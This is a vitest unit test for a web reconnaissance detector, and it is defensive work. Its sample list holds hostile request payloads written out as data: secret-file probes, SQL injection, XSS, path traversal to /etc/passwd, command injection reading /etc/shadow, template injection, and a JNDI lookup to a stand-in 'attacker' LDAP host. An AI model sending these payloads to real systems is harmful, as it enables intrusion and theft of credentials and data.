import { describe, expect, it } from "vitest";
import { ReconnaissanceDetector } from "../../src/detectors/reconnaissance.js";

const detector = new ReconnaissanceDetector();
const ctx = { normalized: "", decoded: [], trust: "untrusted" as const, direction: "input" as const };

const samples: Array<[string, RegExp]> = [
  ["GET /.git/config", /\.git/i],
  ["GET /.env.backup", /secrets/i],
  ["GET /wp-admin/", /well-known admin/i],
  ["GET /actuator/env", /debug\/admin endpoint/i],
  ["GET /backup/db.sql.gz", /backup/i],
  ["POST /?id=1 OR 1=1", /sql injection/i],
  ["GET /?q=<script>alert(1)</script>", /XSS/i],
  ["GET /?u=../../../etc/passwd", /traversal/i],
  ["POST /api/x ;cat /etc/shadow", /command injection/i],
  ["POST /?t={{7*7}}", /template-injection/i],
  ["GET /?x=${jndi:ldap://attacker/a}", /JNDI/i],
  ["user-agent: sqlmap/1.7", /scanner/i],
];

describe("ReconnaissanceDetector", () => {
  it.each(samples)("flags recon pattern in %s", (payload, matcher) => {
    const findings = detector.scan({ content: payload, direction: "input" }, ctx);
    const texts = findings.map(f => f.message).join(" | ");
    expect(texts).toMatch(matcher);
  });
});
